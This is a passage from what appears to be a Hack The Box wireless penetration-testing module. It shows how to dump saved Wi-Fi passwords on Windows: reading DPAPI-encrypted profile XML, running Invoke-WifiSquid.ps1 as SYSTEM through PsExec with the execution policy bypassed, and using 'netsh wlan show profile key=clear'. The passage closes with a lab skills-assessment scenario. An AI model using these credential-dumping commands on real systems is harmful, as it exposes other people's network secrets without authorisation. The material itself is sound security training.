-a----        12/18/2023  11:33 PM           1263 {88DDBC0C-6C2E-4AAF-81A1-DD85032B325F}.xml
-a----         5/26/2025   4:31 AM           1299 {A1FD5102-E555-48DF-82D8-1F45B2FEE71A}.xml
-a----        12/23/2023  12:46 AM           1325 {B4212739-3D96-4FE9-8CD5-8319C5BD4D50}.xml
-a----        12/18/2023  11:33 PM           1293 {FADBADB9-5292-4DB3-BF3A-5139932C5954}.xml
```


If we read any of the XML files, we will see the SSID and associated settings.


```PowerShell-Session
PS C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces\{002DB750-AA7F-42DD-9311-A5E2B67B58DC}> type '.\{88DDBC0C-6C2E-4AAF-81A1-DD85032B325F}.xml'

<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
	<name>HackTheBox-Wifi</name>
	<SSIDConfig>
		<SSID>
			<hex>5265646D69</hex>
			<name>HackTheBox-Wifi</name>
		</SSID>
	</SSIDConfig>
	<connectionType>ESS</connectionType>
	<connectionMode>auto</connectionMode>
	<MSM>
		<security>
			<authEncryption>
				<authentication>WPA2PSK</authentication>
				<encryption>AES</encryption>
				<useOneX>false</useOneX>
			</authEncryption>
			<sharedKey>
				<keyType>passPhrase</keyType>
				<protected>true</protected>
				<keyMaterial>01011000D08C9DDF0115D1118C7A00C04FC297EB01000000FFF867F8C7626A4D8975368E2FB70AF3000000000200000000001066000000010000200000005A0A9254AFBD2C1DEB9291697BD740DFA0735D8B26E5BC0BEBE0C8947BA9E25F000000000E80000000020000200000008A210196969DA281C4BFE735B29FD104526E174BDEA9C0FE671BDB653A41C50A10000000D6C987101050F3B61E710368785CD7AA40000000B72E613FC2F5B97974E76D3C2428B312EFAB751E71732A12F1AF4F39E73458DD14FC0E9CA96CDD7606587D29CAF9BB8B88ADB14GBF870E8C34303A4AB8FD5AE</keyMaterial>
			</sharedKey>
		</security>
	</MSM>
	<MacRandomization xmlns="http://www.microsoft.com/networking/WLAN/profile/v3">
		<enableRandomization>false</enableRandomization>
	</MacRandomization>
</WLANProfile>                      
```


Windows secures saved Wi-Fi passphrases using the [Data Protection API (DPAPI)](https://en.wikipedia.org/wiki/Data_Protection_API). In WPA2-PSK profiles, the encrypted key is stored in the `keyMaterial` field inside XML files located at `C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces`. This encryption is tied to the Local SYSTEM account, meaning the key can only be decrypted on the same machine with access to the proper system context.

Enterprise Wi-Fi credentials are stored differently. While an XML profile may still exist for the network, it often lacks the `keyMaterial` field entirely. Instead, enterprise secrets are saved within the user's registry hive. For the currently logged-in user, credentials reside under the `HKEY_CURRENT_USER (HKCU)` hive. For other users on the system, they can be found under `HKEY_USERS\<SID>\Software\Microsoft\Wlansvc\UserData\Profiles`. Accessing or decrypting these registry-stored secrets requires both elevated permissions and the appropriate user context for DPAPI.

To automate decryption, we can use the [Invoke-WifiSquid.ps1](https://raw.githubusercontent.com/K-Mistele/wifi-squid/refs/heads/master/Invoke-WifiSquid.ps1) script. This tool helps recover stored Wi-Fi credentials by parsing and decrypting the relevant data. To run it, launch PowerShell with SYSTEM-level privileges (for example, by using [PsExec](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)), bypass execution policy restrictions, and then execute the script.


```PowerShell-Session
PS C:\Tools> .\PsExec.exe -i -s powershell
PS C:\Windows\system32> powershell -ep bypass
PS C:\Windows\system32> .\Invoke-WifiSquid.ps1
___
.-'   `'.
/         \
|         ;                                                                                                                                                      |         |           ___.--,
_.._     |0) ~ (0) |    _.---'`__.-( (_.
__.--'`_.. '.__.\    '--. \_.-' ,.--'`     `""`
( ,.--'`   ',__ /./;   ;, '.__.'`    __
_`) )  .---.__.' / |   |\   \__..--""  """--.,_
`---' .'.''-._.-'`_./  /\ '.  \ _.-~~~````~~~-._`-.__.'
| |  .' _.-' |  |  \  \  '.               `~---`
\ \/ .'      \  \   '. '-._)
\/ /         \  \    `=.__`~-.
/ /\         `) )    / / `"".`\
, _.-'.'\ \       / /    ( (     / /
`--~`   ) )     .-'.'      '.'.  | (
(/`    ( (`          ) )  '-;
`      '-;         (-'

Invoke-WifiSquid by @0xblacklight

This tool was developed for research and demonstration purposes only!
Please use it in a legal and responsible manner only.
Found full path to interface folder: C:\programdata\Microsoft\Wlansvc\Profiles\Interfaces\{002DB750-AA7F-42DD-9311-A5E2B67B58DC}

Found XML File for WPA-PSK networks!:
{61BD6A61-E18C-45DC-BD9B-3B8C65E31F5A}.xml
{6B13B6B3-41DF-4022-AB91-1E7A0ECBFB7C}.xml
{88DDBC0C-6C2E-4AAF-81A1-DD85032B325F}.xml
{A1FD5102-E555-48DF-82D8-1F45B2FEE71A}.xml
{B4212739-3D96-4FE9-8CD5-8319C5BD4D50}.xml
{FADBADB9-5292-4DB3-BF3A-5139932C5954}.xml

Mounting HKEY_USERS to HKU:\ (temporarily)

Name           Used (GB)     Free (GB) Provider      Root                                               CurrentLocation
----           ---------     --------- --------      ----                                               ---------------
HKU                                    Registry      HKEY_USERS
Enumerating users whose hives to check...
Found user Administrator - S-1-5-21-3233661111-4054832911-1027144507-500
Found user DefaultAccount - S-1-5-21-3233661111-4054832911-1027144507-503
Found user Guest - S-1-5-21-3233661111-4054832911-1027144507-501
Found user Smith - S-1-5-21-3233661111-4054832911-1027144507-1001
Found user WDAGUtilityAccount - S-1-5-21-3233661111-4054832911-1027144507-504

WPA-PSK Networks:

SSID               DecryptedKey       GUID                                 CredType KeyMaterial
----               ------------       ----                                 -------- -----------
HackTheBox-Wifi    Sup3rSecure12356!  61BD6A61-E18C-45DC-BD9B-3B8C65E31F5A Password 01000000D08C9DDF0115D1118C7A00C04FC2...
HackMe             1234567890         6B13B6B3-41DF-4022-AB91-1E7A0ECBFB7C Password 01000000D08C9DDF0115D1118C7A00C04FC2...
HackTheWireless    1234567890         88DDBC0C-6C2E-4AAF-81A1-DD85032B325F Password 01000000D08C9DDF0115D1118C7A00C04FC2...
SecureWifi         basketba           A1FD5102-E555-48DF-82D8-1F45B2FEE71A Password 01000000D08C9DDF0115D1118C7A00C04FC2...
HackMe2            minecraftover2!    B4212739-3D96-4FE9-8CD5-8319C5BD4D50 Password 01000000D08C9DDF0115D1118C7A00C04FC2...
StarLight          sakasdasdo11       FADBADB9-5292-4DB3-BF3A-5139932C5954 Password 01000000D08C9DDF0115D1118C7A00C04FC2...

WPA2-Enterprise Networks :  
```

As shown in the output above, the script successfully decrypted the credentials stored within the XML files.


### Retrieving the Wi-Fi Credentials from Windows manually

In addition to automated tools, Windows also provides a built-in way to view saved Wi-Fi credentials using the `netsh` command. This method is straightforward and works well when you have Administrator access to the system.

To begin, open a Command Prompt with administrative privileges.

- Press `Win + R`, type `cmd`, then press `Ctrl + Shift + Enter` to launch it as Administrator.

Next, list all the saved Wi-Fi profiles on the system:

```shell
C:\htb> netsh wlan show profile

Profiles on interface Wi-Fi:

Group policy profiles (read only)
---------------------------------
    <None>

User profiles
-------------
    All User Profile     : HTB-Internal

```

This output displays all Wi-Fi networks the device has connected to previously.

To view the stored credentials for a specific profile (in this case, `HTB-Internal`), run the following:

```shell
C:\htb> netsh wlan show profile HTB-Internal key=clear

Profile information
-------------------
    Version                : 1
    Type                   : Wireless LAN
    Name                   : HTB-Internal
    Control options        :
        Connection mode    : Connect automatically
        Network broadcast  : Connect only if this network is broadcasting
        AutoSwitch         : Do not switch to other networks
        MAC Randomization  : Disabled

Connectivity settings
---------------------
    Number of SSIDs        : 1
    SSID name              : "HTB-Internal"
    Network type           : Infrastructure
    Radio type             : [ Any Radio Type ]
    Vendor extension          : Not present

Security settings
-----------------
    Authentication         : WPA2-Personal
    Cipher                 : CCMP
    Authentication         : WPA2-Personal
    Cipher                 : GCMP
    Security key           : Present
    Key Content            : P@ssw0rd123

Cost settings
-------------
    Cost                   : Unrestricted
    Congested              : No
    Approaching Data Limit : No
    Over Data Limit        : No
    Roaming                : No
    Cost Source            : Default
```

The password is displayed under the `Key Content` field in the Security settings. This method doesn't require the target network to be active or in range, making it ideal for offline analysis or post-exploitation credential gathering.

If you're interested in digging deeper into this topic, the following blog posts offer excellent walkthroughs and examples:

- [WiFi Credential Dumping](https://www.r-tec.net/r-tec-blog-wifi-credential-dumping.html)  
- [Dumping Stored Enterprise Wi-Fi Credentials with Invoke-WifiSquid](https://kylemistele.medium.com/dumping-stored-enterprise-wifi-credentials-with-invoke-wifisquid-5a7fe76f800)

---


# Skills Assessment

---

## Scenario

You have just joined `Inlane Corps` as a security consultant. Your manager tasks you with performing a wireless penetration test against the Inlane Corps WiFi network to evaluate its resilience against real-world attacks. The organization relies heavily on its wireless infrastructure to support employees' daily work and access to sensitive data. You are dropped off outside the Inlane Corps headquarters with your laptop, a WiFi adapter capable of monitor mode, and standard penetration testing tools.

---

## In-Scope Targets

| **SSID** | **Description** |
| --------------|-------------------|
| `Inlane-Router` | Inlane main SSID for network access |
| `Inlane-BYOD` | Biomed devices |
| `Inlane-Management` | Inlane's management network access |
| `Inlane-Printers` | Printers and IOT connection network |
| `Inlane-Staging` | Inlane's staging network access |
| `Inlane-Staff` | Inlane's staff network access |
| `Inlane-Corp`|   Inlane's corporate office network |



<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait for 2 minutes after the target spawns before connecting.
</div>
<br>

Apply the tools and techniques discussed in this module to compromise all Wi-Fi networks present in the client environment and submit the relevant flags to complete the skills assessment.

---


